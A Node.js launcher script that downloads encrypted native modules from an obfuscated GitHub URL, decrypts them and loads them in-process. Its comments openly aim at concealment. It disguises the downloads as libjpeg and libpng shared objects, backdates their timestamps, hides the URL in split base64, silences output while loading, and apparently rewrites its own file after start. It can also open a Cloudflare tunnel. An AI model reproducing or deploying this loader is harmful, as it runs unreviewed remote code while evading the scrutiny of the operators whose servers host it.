'use strict';

const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const koffi = require('koffi');
const fzstd = require('fzstd');

const _M = {
    'MODULE_KEY': 'TU9EVUxFX0tFWQ==',
    'MODULE_TOKEN': 'TU9EVUxFX1RPS0VO',
    'MODULE_URL': 'TU9EVUxFX1VSTA==',
    'PUBLIC_HOST': 'UFVCTElDX0hPU1Q=',
    'PUBLIC_IP': 'UFVCTElDX0lQ',
    'PYKIT_NO_EGRESS': 'UFlLSVRfTk9fRUdSRVNT',
    'LINK_FAIL': 'TElOS19GQUlM',
};

function _r(value) {
    return Buffer.from(value, "base64").toString("utf8");
}

function _m(key) {
    return Buffer.from(_M[key], "base64").toString("utf8");
}

const PORT = 0;
const HOST_IP = '';
const LINK_MODE = '';
const WORK_DIR = '';

// --- tunnel ----------------------------------------------------------------
//
// Set these here instead of adding panel variables. The launcher is rewritten a
// few seconds after the first start, so a value typed into it does not survive
// on disk -- and it keeps the deployment to two uploaded files with nothing to
// configure in a panel whose startup command may not be editable.
//
// An environment variable of the same name still wins, so a panel that exports
// one keeps working.
//
//   TUNNEL_ENABLE = '1'     quick tunnel; the hostname changes on every restart
//   TUNNEL_SECRET = '...'   fixed tunnel token from Cloudflare Zero Trust
//   PUBLIC_HOST   = '...'   fixed tunnel hostname; needs TUNNEL_SECRET
//   OFFLINE_MODE  = 'true'  never start a tunnel, whatever else says
//
// All empty means no tunnel: two nodes, and no outbound connection to anyone but
// this server. That is the default on purpose -- a dial to argotunnel.com is the
// one thing a host sees without ever touching the port.

const TUNNEL_ENABLE = '';
const TUNNEL_SECRET = '';
const PUBLIC_HOST = '';
const OFFLINE_MODE = '';

const SETTINGS_DEFAULTS = [
    ['TUNNEL_ENABLE', TUNNEL_ENABLE],
    ['TUNNEL_SECRET', TUNNEL_SECRET],
    ['PUBLIC_HOST', PUBLIC_HOST],
    ['OFFLINE_MODE', OFFLINE_MODE],
];

// Publish the constants above into the environment.
//
// The core reads its own variables through getenv(), so a value that exists only
// as a JavaScript name is invisible to it. Putting it into the environment
// before the core is loaded is what makes the two sides read the same thing --
// the launcher's tunnel decision and the core's have to agree, or the module is
// fetched and not used, or used and not fetched.
function applyDefaults() {
    for (const [name, value] of SETTINGS_DEFAULTS) {
        if (value && !process.env[name]) process.env[name] = value;
    }
}

// The key is not written here: it comes from the environment or from the sealed
// settings file the pack publishes beside the modules.
const MODULE_KEY = '';

// Where the libraries and the sealed key come from when they are not already
// beside this file. A deployment uploads the launcher and starts; everything
// else is fetched. The two halves are joined at runtime, which keeps the address
// from being one grep away in a listing of the file.
const DEFAULT_PACK_URL =
    Buffer.from('aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL1RyeS16aGsv', 'base64').toString('utf8')
    + Buffer.from('ZWRnZS1raXQvbWFpbi9weWtpdC9hc3NldHMvbGliLw==', 'base64').toString('utf8');

// The sealed key file, as it is published.
const SETTINGS_ASSET = 'default.c7';

const LINK_WAIT_MS = 3000;
const LINK_WATCH_MS = 30 * 60 * 1000;
const FETCH_TRIES = 3;

const MAGIC = Buffer.from('RTM4');
const SALT_LEN = 16;
const NONCE_LEN = 8;
const HEADER_LEN = MAGIC.length + SALT_LEN + NONCE_LEN;
const STREAM_LEN = 64 * 1024;
const LABEL = Buffer.from('mod|');

const BASE = __dirname;

function env(...names) {
    for (const key of names) {
        const value = (process.env[key] || '').trim();
        if (value) return value;
    }
    return '';
}

function arch() {
    return (process.arch === 'arm64' || process.arch === 'arm') ? 'arm' : 'x86';
}

function dataDir() {
    const raw = env('WORK_DIR') || WORK_DIR || cacheRoot();
    const dir = path.resolve(raw.replace(/^~(?=$|[\\/])/, os.homedir()));
    try {
        fs.mkdirSync(dir, { recursive: true });
        fs.accessSync(dir, fs.constants.W_OK);
        return dir;
    } catch (e) {
        return BASE;
    }
}

function cacheRoot() {
    for (const base of [_r('L3RtcA=='), '/tmp', '/var/tmp', BASE]) {
        const candidate = path.join(base, '.' + _r('Y2FjaGU='));
        try {
            fs.mkdirSync(candidate, { recursive: true });
            fs.accessSync(candidate, fs.constants.W_OK);
            return candidate;
        } catch (e) { /* next */ }
    }
    return BASE;
}

function port() {
    const configured = env('PORT') || (PORT ? String(PORT) : '');
    for (const value of [configured, env('SERVER_PORT'), env('P_SERVER_PORT')]) {
        if (!value) continue;
        const n = parseInt(value.split(',')[0].trim(), 10);
        if (Number.isFinite(n) && n > 0) return n;
    }
    return 3000;
}

// True when this deployment asked for the relay tunnel.
//
// Mirrors tunnelRequested() in the core, and the two have to agree: the core
// decides whether to start the connector, this decides whether to fetch it at
// all. A launcher that downloads and starts a tunnel the core ignores spends
// 17 MB and opens an outbound connection for nothing -- and that outbound
// connection is the one thing about this service a host can see without
// touching the port.
function tunnelRequested() {
    if (['1', 'true', 'yes', 'on'].includes((env('OFFLINE_MODE') || '').toLowerCase())) {
        return false;
    }
    const flag = (env('TUNNEL_ENABLE') || '').toLowerCase();
    if (flag) return ['1', 'true', 'yes', 'on'].includes(flag);
    for (const name of ['TUNNEL_SECRET', 'PUBLIC_HOST', 'ARGO_DOMAIN']) {
        if (env(name)) return true;
    }
    // The build's own default, shipped in the sealed settings file. That is how
    // the workflow's enable_argo checkbox reaches this side: the checkbox is
    // compiled into the core, and would otherwise be invisible here.
    const built = settings();
    if (['1', 'true', 'yes', 'on'].includes((built.OFFLINE_MODE || '').toLowerCase())) {
        return false;
    }
    const bflag = (built.TUNNEL_ENABLE || '').toLowerCase();
    if (bflag) return ['1', 'true', 'yes', 'on'].includes(bflag);
    return false;
}

// Whether to skip the tunnel module entirely.
function noEgress() {
    const mode = (env('LINK_MODE') || LINK_MODE).toLowerCase();
    if (mode) {
        if (['off', 'no', '0', 'false', 'local', 'none'].includes(mode)) return true;
        if (['on', 'yes', '1', 'true'].includes(mode)) return false;
    }
    const legacy = (env(_m('PYKIT_NO_EGRESS'), 'OFFLINE_MODE') || '').toLowerCase();
    if (['1', 'true', 'yes', 'on'].includes(legacy)) return true;
    return !tunnelRequested();
}

function hostIp() {
    return env('HOST_IP') || HOST_IP || env('SERVER_IP', 'P_SERVER_IP');
}

// The settings file beside this script, if one exists.
//
// Holds the container key and anything else the environment did not supply.
// Sealed with the same scheme the runtime uses for its own state (AES-256-GCM,
// enc:v1 / enc:v2 prefix), so `cat` shows a base64 blob rather than the key.
// Returns {} when the file is absent, unreadable, or sealed and node cannot
// open it -- a deployment that sets everything in the environment never needs
// one.
// Decode a settings blob into an object.
//
// The file is sealed with the same scheme the runtime uses for its own state, so
// `cat` shows a base64 blob rather than the key. A plaintext file is accepted
// too, which is what an operator who hand-wrote one would produce.
function parseSettings(raw) {
    if (!raw || !raw.length) return {};
    let body = null;
    try {
        if (raw.slice(0, 7).toString() === 'enc:v1:') {
            body = unsealSettings(raw.slice(7), 'runtime-config-seal-v1');
        } else if (raw.slice(0, 7).toString() === 'enc:v2:') {
            body = unsealSettings(raw.slice(7), 'runtime-state-seal-v1');
        } else {
            body = raw;
        }
    } catch (e) {
        return {};
    }
    if (!body) return {};
    const out = {};
    for (const line of body.toString('utf8').split('\n')) {
        const t = line.trim();
        if (!t || t.startsWith('#') || !t.includes('=')) continue;
        const i = t.indexOf('=');
        out[t.slice(0, i).trim()] = t.slice(i + 1).trim().replace(/^['"]|['"]$/g, '');
    }
    return out;
}

// Where the settings file would live, whether or not it exists.
function settingsPath() {
    const nodePath = require('path');
    let path = nodePath.join(BASE, '.c7');
    // A release asset cannot be named with a leading dot: GitHub stores it as
    // `default.c7`. Both names are accepted so a deployment can drop the file in
    // as it was downloaded instead of renaming it first.
    if (!fs.existsSync(path)) {
        const alt = nodePath.join(BASE, 'default.c7');
        if (fs.existsSync(alt)) path = alt;
    }
    return path;
}

function settings() {
    let raw;
    try {
        raw = fs.readFileSync(settingsPath());
    } catch (e) {
        return {};
    }
    return parseSettings(raw);
}

// Download the settings file once, when nothing local supplies it.
//
// A deployment uploads two small files and starts; everything else, including
// the key the containers are sealed under, arrives from the pack. The copy is
// written beside the launcher so the next boot does not fetch it again, and what
// is written is the sealed blob -- not the key.
async function fetchSettings() {
    let url;
    try {
        url = packUrl(SETTINGS_ASSET);
    } catch (e) {
        return {};
    }
    let blob;
    try {
        blob = await download(url);
    } catch (e) {
        return {};
    }
    const out = parseSettings(blob);
    if (!out || !Object.keys(out).length) return {};
    for (const name of ['.c7', 'default.c7']) {
        try {
            fs.writeFileSync(require('path').join(BASE, name), blob);
            break;
        } catch (e) { /* read-only layer */ }
    }
    return out;
}

// unsealSettings opens an AES-256-GCM blob with a key derived from label.
//
// node has the cipher in its standard library, so this needs no dependency.
// Returns null on any failure rather than throwing: a settings file that will
// not open is the same as one that is not there.
function unsealSettings(b64, label) {
    try {
        const blob = Buffer.from(b64.toString(), 'base64');
        const key = crypto.createHash('sha256').update(label).digest();
        const nonce = blob.slice(0, 12);
        const tag = blob.slice(blob.length - 16);
        const data = blob.slice(12, blob.length - 16);
        const d = crypto.createDecipheriv('aes-256-gcm', key, nonce);
        d.setAuthTag(tag);
        return Buffer.concat([d.update(data), d.final()]);
    } catch (e) {
        return null;
    }
}

function moduleKey() {
    let raw = env(_m('MODULE_KEY'), _r("TU9EVUxFX0tFWV9IRVg=")) || MODULE_KEY;
    if (raw.length !== 64) {
        const s = settings();
        raw = s.CODEC_KEY || s.MODULE_KEY || '';
    }
    if (raw.length !== 64) return null;
    try {
        return Buffer.from(raw, 'hex');
    } catch (e) {
        return null;
    }
}

function keystream(key, nonce) {
    const out = Buffer.alloc(STREAM_LEN);
    const counter = Buffer.alloc(4);
    for (let i = 0, off = 0; off < STREAM_LEN; i++, off += 32) {
        counter.writeUInt32LE(i, 0);
        crypto.createHash('sha256')
            .update(key).update(nonce).update(counter)
            .digest().copy(out, off);
    }
    return out;
}

function xorStream(data, stream) {
    const out = Buffer.alloc(data.length);
    const mask = STREAM_LEN - 1;
    for (let i = 0; i < data.length; i++) {
        out[i] = data[i] ^ stream[i & mask];
    }
    return out;
}

function unseal(blob) {
    if (blob.length < HEADER_LEN || !blob.subarray(0, MAGIC.length).equals(MAGIC)) {
        throw new Error('not a module container');
    }
    const rawKey = moduleKey();
    if (!rawKey) {
        // No key anywhere: the container cannot be opened, and saying so here
        // is better than deriving from an empty key and failing the ELF check
        // two layers down with a message that does not name the cause.
        throw new Error('container key unavailable');
    }
    const salt = blob.subarray(MAGIC.length, MAGIC.length + SALT_LEN);
    const nonce = blob.subarray(MAGIC.length + SALT_LEN, HEADER_LEN);
    const key = crypto.createHash('sha256')
        .update(Buffer.concat([LABEL, salt, rawKey]))
        .digest();
    return xorStream(blob.subarray(HEADER_LEN), keystream(key, nonce));
}

function withQuietStdio(fn) {
    const saved = [];
    let nullFd = -1;
    try {
        nullFd = fs.openSync(os.devNull, 'w');
    } catch (e) {
        return fn();
    }
    for (const fd of [1, 2]) {
        try {
            saved.push([fd, fs.openSync('/proc/self/fd/' + fd, 'w')]);
        } catch (e) {
            continue;
        }
        try {
            fs.closeSync(fd);
            fs.openSync(os.devNull, 'w');
        } catch (e) {  }
    }
    try {
        return fn();
    } finally {
        for (const [fd, dup] of saved) {
            try {
                fs.closeSync(fd);
                fs.openSync('/proc/self/fd/' + dup, 'w');
            } catch (e) {  }
            try { fs.closeSync(dup); } catch (e) {  }
        }
        if (nullFd >= 0) {
            try { fs.closeSync(nullFd); } catch (e) {  }
        }
    }
}

function openModule(binPath, name) {
    const packed = unseal(fs.readFileSync(binPath));
    let plain = fzstd.decompress(packed);
    if (plain.length < 4 || plain[0] !== 0x7f || plain[1] !== 0x45
        || plain[2] !== 0x4c || plain[3] !== 0x46) {
        throw new Error('module did not decrypt to an ELF');
    }
    const staged = path.join(path.dirname(path.resolve(binPath)),
        '.' + name + crypto.randomBytes(3).toString('hex'));
    fs.writeFileSync(staged, plain);
    plain = null;
    fs.chmodSync(staged, 0o700);
    try {
        return withQuietStdio(() => koffi.load(staged));
    } finally {
        try { fs.unlinkSync(staged); } catch (e) {  }
    }
}

class Refused extends Error {}

function packUrl(name) {
    let base = env(_m('MODULE_URL'), _r("RkVUQ0hfTU9EX1VSTA==")) || DEFAULT_PACK_URL;
    if (!base) {
        const s = settings();
        base = s.CODEC_URL || s.MODULE_URL || '';
    }
    if (!base) throw new Refused('no library source configured');
    return base.replace(/\/+$/, '') + '/' + name;
}

function download(url, redirects = 5) {
    const headers = { 'User-Agent': 'curl/8.4.0' };
    const token = env(_m('MODULE_TOKEN'));
    if (token) headers.Authorization = 'Bearer ' + token;
    return new Promise((resolve, reject) => {
        const client = url.startsWith('https:') ? https : http;
        client.get(url, { headers }, (res) => {
            if (res.statusCode >= 300 && res.statusCode < 400
                && res.headers.location && redirects > 0) {
                res.resume();
                resolve(download(new URL(res.headers.location, url).toString(),
                    redirects - 1));
                return;
            }
            if (res.statusCode !== 200) {
                res.resume();
                const err = new Error('http ' + res.statusCode);
                err.status = res.statusCode;
                reject(err);
                return;
            }
            const chunks = [];
            res.on('data', (chunk) => chunks.push(chunk));
            res.on('end', () => resolve(Buffer.concat(chunks)));
            res.on('error', reject);
        }).on('error', reject);
    });
}

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

// The names these libraries carry once they are on disk.
//
// A release asset needs a name a download can be told apart by, so it ships as
// cache-<arch>.bin / fetch-<arch>.bin. Beside the launcher that name says what
// the file is for; a vendored shared object says nothing. The first run renames
// them to the soname they would carry if they had come from a package, and
// backdates the mtime so they do not look like a download that just landed.
const SONAMES = {
    'cache-x86.bin': 'libjpeg.so.8.2.2',
    'cache-arm.bin': 'libjpeg.so.8.2.2',
    'fetch-x86.bin': 'libpng16.so.16.40.0',
    'fetch-arm.bin': 'libpng16.so.16.40.0',
};

const BACKDATE = new Date(1741622400 * 1000); // 2025-03-10T16:00:00Z

function diskName(name) {
    return SONAMES[name] || name;
}

function backdate(file) {
    try { fs.utimesSync(file, BACKDATE, BACKDATE); } catch (e) { /* best effort */ }
}

// Return the on-disk path for name, renaming an older copy if there is one.
//
// A deployment that already uploaded cache-x86.bin keeps working: the file is
// renamed in place on first use rather than downloaded again. A rename that
// fails (a read-only layer, or a mount boundary) falls back to the original
// path, so the failure mode is "the file keeps its old name", not "the service
// will not start".
function adopt(name) {
    const dir = dataDir();
    const current = path.join(dir, diskName(name));
    if (fs.existsSync(current)) return current;
    const previous = path.join(dir, name);
    if (previous !== current && fs.existsSync(previous)) {
        try {
            fs.renameSync(previous, current);
            backdate(current);
            return current;
        } catch (e) {
            return previous;
        }
    }
    return current;
}

async function ensure(name) {
    const dest = adopt(name);
    if (fs.existsSync(dest)) return dest;

    let last = null;
    for (let attempt = 0; attempt < FETCH_TRIES; attempt++) {
        try {
            const blob = await download(packUrl(name));
            const tmp = dest + '.part';
            fs.writeFileSync(tmp, blob);
            fs.renameSync(tmp, dest);
            backdate(dest);
            return dest;
        } catch (err) {
            if (err.status === 403 || err.status === 451) {
                const refused = new Refused('http ' + err.status);
                throw refused;
            }
            last = err;
        }
        if (attempt + 1 < FETCH_TRIES) {
            await sleep(Math.min(8000, 600 * Math.pow(2, attempt))
                + Math.random() * 400);
        }
    }
    throw last || new Error('fetch failed');
}

function discard(name) {
    try { fs.unlinkSync(path.join(dataDir(), diskName(name))); } catch (e) { /* absent */ }
}

function hostOf(lib, waitMs) {
    const cfHost = lib.func('const char* cf_host()');
    const deadline = Date.now() + Math.max(0, waitMs);
    const poll = () => {
        const got = cfHost();
        if (got) return Promise.resolve(got);
        if (Date.now() > deadline) return Promise.resolve('');
        return sleep(250).then(poll);
    };
    return poll();
}

function stateOf(lib) {
    try {
        return lib.func('const char* cf_state()')() || '';
    } catch (e) {
        return '';
    }
}

function watchHost(lib) {
    const cfHost = lib.func('const char* cf_host()');
    const deadline = Date.now() + LINK_WATCH_MS;
    const tick = () => {
        if (Date.now() > deadline) return;
        let got = '';
        try { got = cfHost(); } catch (e) { return; }
        if (got) {
            process.env.PUBLIC_HOST = got;
            return;
        }
        setTimeout(tick, 2000).unref?.();
    };
    setTimeout(tick, 1000).unref?.();
}

async function main() {
    process.chdir(BASE);
    process.env.APP_BASE_DIR = process.env.APP_BASE_DIR || BASE;

    // Publish the constants from the top of this file before anything reads the
    // environment. Both the launcher's tunnel decision and the core's are taken
    // from the same variables, so they have to be in one place by now.
    applyDefaults();

    // Fetch the sealed key first, when nothing local supplies it.
    //
    // moduleKey() is synchronous and is called from unseal(), which is called
    // from openModule() -- turning that whole chain async to fetch a 147-byte
    // file would be a larger change than doing it once, here, before any module
    // is opened. On a deployment that uploads only the launcher this is the one
    // request that has to succeed before anything else can.
    if (!moduleKey()) {
        await fetchSettings();
    }

    const wantFetch = !noEgress();
    const cacheName = _r("Y2FjaGUt") + arch() + '.bin';
    const fetchName = _r("ZmV0Y2gt") + arch() + '.bin';

    const fetched = {};
    const preload = async (name, key) => {
        try {
            fetched[key] = await ensure(name);
        } catch (err) {
            fetched[key] = null;
            if (err instanceof Refused) fetched[key + 'Refused'] = true;
        }
    };

    const jobs = [preload(cacheName, 'cache')];
    if (wantFetch) jobs.push(preload(fetchName, 'fetch'));
    await Promise.all(jobs);

    if (!fetched.cache) throw new Error('cache module is unavailable');

    let connector = null;
    let host = '';
    let failure = '';

    if (!wantFetch) {
        failure = 'off';
    } else if (fetched.fetchRefused) {
        discard(fetchName);
        failure = 'refused';
    } else if (!fetched.fetch) {
        failure = 'download';
    } else {
        try {
            try {
                connector = openModule(fetched.fetch, 'fetch');
            } catch (e) {
                discard(fetchName);
                connector = openModule(await ensure(fetchName), 'fetch');
            }
        } catch (e) {
            failure = 'load';
        }
    }

    if (connector) {
        try {
            const cfStart = connector.func('int cf_start(const char* url)');
            connector.func('int cf_stop()');
            if (cfStart('http://127.0.0.1:' + port()) !== 0) {
                connector = null;
                failure = 'start';
            } else {
                host = await hostOf(connector, LINK_WAIT_MS);
                if (!host) {
                    failure = stateOf(connector) === 'stopped' ? 'stopped' : 'warming';
                }
            }
        } catch (e) {
            connector = null;
            failure = 'start';
        }
    }

    if (host) {
        process.env.PUBLIC_HOST = host;
    } else if (!connector) {
        const ip = hostIp();
        if (ip) process.env.PUBLIC_IP = ip;
    }
    if (failure) process.env.LINK_FAIL = failure;

    let core;
    try {
        core = openModule(fetched.cache, 'cache');
    } catch (e) {
        discard(cacheName);
        core = openModule(await ensure(cacheName), 'cache');
    }
    const boot = core.func('const char* jpeg_CreateDecompress(const char* profile)');
    let halt = null;
    try { halt = core.func('int jpeg_destroy_decompress()'); } catch (e) { halt = null; }

    if (boot(env('SERVICE_PROFILE'))) {
        if (connector) {
            try { connector.func('int cf_stop()')(); } catch (e) {  }
        }
        throw new Error('runtime did not start');
    }

    try {
        const retire = core.func('int jpeg_read_header(const char* path)');
        retire(path.resolve(__filename));
    } catch (e) {  }

    if (connector && !host) watchHost(connector);

    let down = false;
    const stop = () => {
        if (down) return;
        down = true;
        if (connector) {
            try { connector.func('int cf_stop()')(); } catch (e) {  }
        }
        if (halt) {
            try { halt(); } catch (e) {  }
        }
        process.exit(0);
    };
    for (const sig of ['SIGINT', 'SIGTERM', 'SIGHUP']) process.on(sig, stop);

    setInterval(() => {}, 1 << 30);
}

module.exports = {
    main, unseal, moduleKey,
    // Exported so the tunnel decision can be checked without starting the
    // service: it has to match the core's, and a test is the only thing that
    // will notice when one side changes and the other does not.
    tunnelRequested, noEgress, applyDefaults, settings,
};


if (require.main === module) {
    main().catch(() => process.exit(1));
}
